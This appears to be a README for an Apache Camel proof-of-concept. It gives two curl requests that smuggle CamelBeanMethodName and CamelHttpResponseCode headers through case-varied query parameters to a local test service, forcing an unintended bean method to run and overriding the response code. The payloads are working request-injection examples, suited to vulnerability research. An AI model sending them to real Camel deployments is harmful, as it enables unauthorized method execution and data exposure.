# camel-PoC

## CamelBeanMethodName PoC
Once running, run something like this:
`curl --path-as-is -i -s -k -X $'POST' \
    -H $'Host: localhost:9443' -H $'Content-Type: text/html' -H $'Connection: keep-alive' \
    $'http://localhost:9443/services/methodtest?CAmelBeanMethodName=flag(*,%24%7bexchange.getOut().setBody(%24%7bpretty(%24%7blogExchange%7d)%7d)%7d)'`
Notice that the `/services/methodtest` endpoint is supposed to execute the logMessage endpoint in the code but if you look at the logs you will see the message "Flag method running" indicating "flag()" method was run instead. If the query parameter `CamelBeanMethodName` is sent instead you will see that the exchange object is not printed in the response body.

## CamelHttpResponseCode PoC
`curl --path-as-is -i -s -k -X $'GET' \
    -H $'Host: localhost:9443' -H $'Content-Type: text/html' -H $'Connection: keep-alive' \
    $'http://localhost:9443/services/headers?CAmelHttpResponseCode=451'`
Notice you will receive a response code of 451 instead of 200 

